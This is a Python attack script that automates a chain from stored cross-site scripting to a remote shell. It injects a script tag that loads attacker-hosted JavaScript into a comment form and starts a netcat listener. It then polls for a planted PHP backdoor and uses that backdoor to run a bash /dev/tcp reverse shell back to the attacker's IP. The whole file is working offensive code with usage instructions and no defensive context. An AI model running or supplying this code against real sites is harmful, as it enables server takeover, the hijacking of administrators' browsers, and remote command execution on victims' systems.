#!/usr/bin/env python3
"""
XSS to Reverse Shell - Full Automation
"""

import requests
import threading
import time
import socket
import subprocess
import sys

class XSSExploit:
    def __init__(self, victim_url, attacker_ip, payload_url):
        self.victim_url = victim_url
        self.attacker_ip = attacker_ip
        self.payload_url = payload_url
        self.shell_uploaded = False
        
    def inject_payload(self):
        """Inject XSS payload into vulnerable endpoint"""
        payload = f'<script src="{self.payload_url}"></script>'
        
        # POST to vulnerable comment endpoint
        data = {
            'author': 'System',
            'comment': payload
        }
        
        try:
            r = requests.post(f'{self.victim_url}/', data=data)
            print(f'[+] Payload injected: {self.payload_url}')
            return True
        except Exception as e:
            print(f'[-] Injection failed: {e}')
            return False
    
    def start_reverse_shell_listener(self):
        """Start netcat listener in background"""
        print(f'[+] Starting reverse shell listener on port 4444')
        
        def listener():
            subprocess.run([
                'nc', '-lvnp', '4444'
            ])
        
        thread = threading.Thread(target=listener)
        thread.daemon = True
        thread.start()
        
    def check_shell_upload(self):
        """Check if web shell was uploaded"""
        shell_url = f'{self.victim_url}/uploads/backdoor.php'
        try:
            r = requests.get(shell_url)
            if r.status_code == 200:
                print('[+] Web shell uploaded successfully!')
                self.shell_uploaded = True
                return True
        except:
            pass
        return False
    
    def trigger_shell(self):
        """Trigger the web shell to connect back"""
        if not self.shell_uploaded:
            print('[-] Shell not uploaded yet')
            return
        
        cmd = f'bash -c "bash -i >& /dev/tcp/{self.attacker_ip}/4444 0>&1"'
        shell_url = f'{self.victim_url}/uploads/backdoor.php?cmd={requests.utils.quote(cmd)}'
        
        print(f'[+] Triggering reverse shell...')
        try:
            requests.get(shell_url)
            print(f'[+] Check your listener on port 4444!')
        except Exception as e:
            print(f'[-] Failed to trigger shell: {e}')
    
    def run(self):
        """Execute full attack chain"""
        print("[+] Starting XSS to Reverse Shell Attack")
        print(f"[+] Target: {self.victim_url}")
        print(f"[+] Attacker IP: {self.attacker_ip}")
        
        # Step 1: Start listener
        self.start_reverse_shell_listener()
        time.sleep(2)
        
        # Step 2: Inject payload
        if not self.inject_payload():
            print("[-] Attack failed at injection stage")
            return
        
        # Step 3: Wait for payload to execute
        print("[+] Waiting 5 seconds for payload to execute...")
        time.sleep(5)
        
        # Step 4: Check if shell was uploaded
        for attempt in range(10):
            if self.check_shell_upload():
                break
            time.sleep(2)
        else:
            print("[-] Shell not uploaded - admin may not have visited the page")
            print("[+] The attack will trigger when an admin visits the page")
            return
        
        # Step 5: Trigger reverse shell
        self.trigger_shell()
        print("[+] Attack complete! Check your listener.")

if __name__ == '__main__':
    if len(sys.argv) < 3:
        print("Usage: python xss_to_shell.py <victim_url> <attacker_ip>")
        print("Example: python xss_to_shell.py http://localhost:8080 10.0.0.1")
        sys.exit(1)
    
    victim = sys.argv[1]
    attacker_ip = sys.argv[2]
    payload_url = f'http://{attacker_ip}:8000/payload'
    
    exploit = XSSExploit(victim, attacker_ip, payload_url)
    exploit.run()
